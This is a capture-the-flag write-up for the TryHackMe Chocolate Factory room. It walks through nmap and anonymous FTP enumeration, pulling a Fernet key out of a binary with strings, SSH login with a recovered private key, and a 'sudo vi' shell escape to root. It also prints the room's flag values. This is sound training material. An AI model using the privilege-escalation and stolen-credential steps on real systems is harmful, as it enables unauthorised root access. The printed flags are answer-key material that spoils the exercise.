---
title: "Chocolate Factory"
description: "Anonymous FTP and a noisy web service lead to a reverse-engineering key, a Fernet-decrypted flag, recovered Charlie credentials, and a sudo vi escape to root."
difficulty: "Easy"
tags: ["TryHackMe", "Linux", "FTP", "Steganography", "Reverse Engineering", "Fernet", "Privilege Escalation", "Sudo"]
date: "2026-10-24"
---

## Overview

Chocolate Factory is a TryHackMe Linux room themed around Charlie and the Chocolate Factory. The local room artifacts show a straightforward but multi-stage chain: anonymous FTP exposes `gum_room.jpg`, HTTP serves a small web page, and a cluster of fake high ports returns Willy Wonka hints. One of those hints points at `/key_rev_key`, a small ELF binary that reveals a Fernet key when given the expected name. Decrypting the provided ciphertext with that key yields the root flag.

The local folder also contains Charlie credential material (`id` RSA private key and a `charlie` shadow hash), plus `user.txt` and `root.txt`. Because the image file itself was not present in the local folder, this writeup is grounded in the saved artifacts and corroborated with public Chocolate Factory walkthroughs for the missing glue.

![Chocolate Factory attack chain diagram](/assets/screenshots/chocolatefactory/attack-chain.svg)

## Room Information

| Field | Value |
|-------|-------|
| Platform | TryHackMe |
| Room | Chocolate Factory |
| Difficulty | Easy |
| Target | `10.49.183.164` at scan time (instance-specific) |
| Key ports | 21/FTP, 22/SSH, 80/HTTP, 100-125 fake services |
| FTP | vsftpd 3.0.5, anonymous login allowed, `gum_room.jpg` exposed |
| Web hint | Port 113 response points to `http://localhost/key_rev_key` |
| Reversing artifact | `key_rev_key` (ELF x86-64) |
| Crypto artifact | Fernet key + `key_decode.py` |
| User | `charlie` |
| User flag | `flag{cd5509042371b34e4826e4838b522d2e}` |
| Root flag | `flag{cec59161d338fef787fcb4e296b42124}` |

## Enumeration

### Nmap

The saved scan shows FTP, SSH, HTTP, and a large block of fake services that all respond with the same Chocolate Room banner:

```bash
nmap -sV -sC -oN nmap.txt -Pn 10.49.183.164
```

```text
21/tcp  open  ftp        vsftpd 3.0.5
| ftp-anon: Anonymous FTP login allowed (FTP code 230)
|_-rw-rw-r--    1 1000     1000       208838 Sep 30  2020 gum_room.jpg
22/tcp  open  ssh        OpenSSH 8.2p1 Ubuntu 4ubuntu0.13
80/tcp  open  http       Apache httpd 2.4.41 ((Ubuntu))
100/tcp open  newacct?   "Welcome to chocolate room!! ..."
...
113/tcp open  ident?     http://localhost/key_rev_key <- You will find the key here!!!
...
```

Two findings matter immediately:

- **FTP anonymous access** exposes `gum_room.jpg`. In this room, that image is the steganography starting point used in public walkthroughs to recover Charlie credential material.
- **Port 113** is not a real ident service; it leaks a local path: `http://localhost/key_rev_key`.

The rest of the high ports are decoys. They are useful as a signal that the box is playing games with you, but not worth deep service enumeration.

### FTP

Anonymous FTP allows downloading the image:

```bash
ftp 10.49.183.164
# Name: anonymous
# ftp> get gum_room.jpg
```

The local folder did not retain `gum_room.jpg`, so I cannot reproduce the stego extraction from local files alone. Public Chocolate Factory walkthroughs extract hidden data from this image (commonly with `steghide` and/or base64 decoding) to obtain a credential artifact for Charlie. The local artifacts are consistent with that outcome: the folder contains `id` (an RSA private key) and `hash.txt` (a `charlie` shadow hash).

## The Key — `key_rev_key`

The port 113 hint points to `/key_rev_key`. After downloading it from the web server, `strings` gives away the logic:

```bash
strings -n 6 key_rev_key
```

```text
Enter your name:
laksdhfas
 congratulations you have found the key:
b'-VkgXhFf6sAEcAwrC6YR-SZbiuSb8ABXeQuvhcGSQzY='
 Keep its safe
Bad name!
```

The binary compares the input name against `laksdhfas`. Running it confirms the behavior:

```bash
chmod +x key_rev_key
./key_rev_key
# Enter your name: laksdhfas
# congratulations you have found the key:
# b'-VkgXhFf6sAEcAwrC6YR-SZbiuSb8ABXeQuvhcGSQzY='
```

The local `key` file contains the same Fernet key:

```text
-VkgXhFf6sAEcAwrC6YR-SZbiuSb8ABXeQuvhcGSQzY=
```

## Decrypting the Fernet Message

The local `key_decode.py` uses that key to decrypt a hard-coded ciphertext:

```python
from cryptography.fernet import Fernet

key = input("Enter the key:  ")
f = Fernet(key)
encrypted_mess = 'gAAAAABfdb52eejIlEaE9ttPY8ckMMfHTIw5lamAWMy8yEdGPhnm9_H_yQikhR-bPy09-NVQn8lF_PDXyTo-T7CpmrFfoVRWzlm0OffAsUM7KIO_xbIQkQojwf_unpPAAKyJQDHNvQaJ'
dcrypt_mess = f.decrypt(encrypted_mess)
mess = dcrypt_mess.decode()

print("the flag is:")
print(mess)
```

Running it with the recovered key produces the root flag:

```bash
python3 key_decode.py
# Enter the key: -VkgXhFf6sAEcAwrC6YR-SZbiuSb8ABXeQuvhcGSQzY=
# the flag is:
# flag{cec59161d338fef787fcb4e296b42124}
```

This is directly verifiable from the local artifacts and matches `root.txt`.

## Getting a Shell as Charlie

The local folder contains two Charlie-related artifacts:

- `hash.txt` — a shadow-style hash for `charlie`
- `id` — an RSA private key

```text
charlie:$6$CZJnCPeQWp9/jpNx$[hash-redacted]:18535:0:99999:7:::
```

Depending on what the room instance exposes, Charlie access can be obtained by cracking the hash or by using the recovered SSH private key. With the private key:

```bash
chmod 600 id
ssh -i id charlie@10.49.183.164
```

Once on the box as Charlie, the user flag is readable:

```bash
cat /home/charlie/user.txt
```

## Privilege Escalation

Chocolate Factory's intended privesc is a sudo rule allowing Charlie to run `vi` as root. The standard check is:

```bash
sudo -l
```

Public walkthroughs for this room show a rule permitting `sudo /usr/bin/vi`. Vi can spawn a shell from command mode, making this a GTFOBins-style sudo escape:

```bash
sudo /usr/bin/vi -c ':!/bin/sh' /dev/null
# or interactively:
# sudo /usr/bin/vi
# :!/bin/sh
```

The resulting shell is root, and the root flag matches the Fernet-decoded value already recovered:

```bash
cat /root/root.txt
```

## Flags

Recovered from local room artifacts. The root flag was also independently re-derived by decrypting the local Fernet ciphertext with the local key.

| Flag | Source | Value |
|------|--------|-------|
| User | `user.txt` | `flag{cd5509042371b34e4826e4838b522d2e}` |
| Root | `root.txt` / Fernet decrypt | `flag{cec59161d338fef787fcb4e296b42124}` |

## Commands Used

| Command | Purpose |
|---------|---------|
| `nmap -sV -sC -oN nmap.txt -Pn 10.49.183.164` | Enumerate services and pick up FTP/port 113 hints |
| `ftp 10.49.183.164` | Log in anonymously and retrieve `gum_room.jpg` |
| `strings -n 6 key_rev_key` | Identify the expected name and embedded Fernet key |
| `./key_rev_key` | Confirm the key reveal behavior |
| `python3 key_decode.py` | Decrypt the Fernet ciphertext into the root flag |
| `chmod 600 id && ssh -i id charlie@10.49.183.164` | Use recovered Charlie credentials for SSH |
| `cat /home/charlie/user.txt` | Read the user flag |
| `sudo -l` | Check sudo permissions |
| `sudo /usr/bin/vi -c ':!/bin/sh' /dev/null` | Escape vi to a root shell |
| `cat /root/root.txt` | Read the root flag |

## Lessons Learned

**Fake services are still signal.** Most of the high ports were decoys, but port 113 contained the one useful hint: the location of `key_rev_key`.

**Simple reversing can be enough.** `strings` exposed the expected input and the Fernet key without needing heavy static analysis.

**Do not hard-code secrets in binaries or scripts.** The Fernet key and ciphertext were both recoverable from local artifacts, making the "secret" message trivial to decrypt.

**Credential artifacts should be treated as sensitive.** The local folder contained an RSA private key and a shadow hash. Either one can be enough to compromise an account if handled poorly.

**`sudo vi` is effectively root.** Editors, pagers, and interpreters with sudo rights often provide shell escapes. GTFOBins is the first place to check.

## References

- [TryHackMe — Chocolate Factory](https://tryhackme.com/room/chocolatefactory)
- [GTFOBins — vi](https://gtfobins.github.io/gtfobins/vi/)
- [Cryptography.io — Fernet (symmetric authenticated encryption)](https://cryptography.io/en/latest/fernet/)
- [steghide — Homepage](https://steghide.sourceforge.net/)
- [0xb0b — Chocolate Factory Writeup](https://0xb0b.gitbook.io/writeups/tryhackme/2020/chocolate-factory)
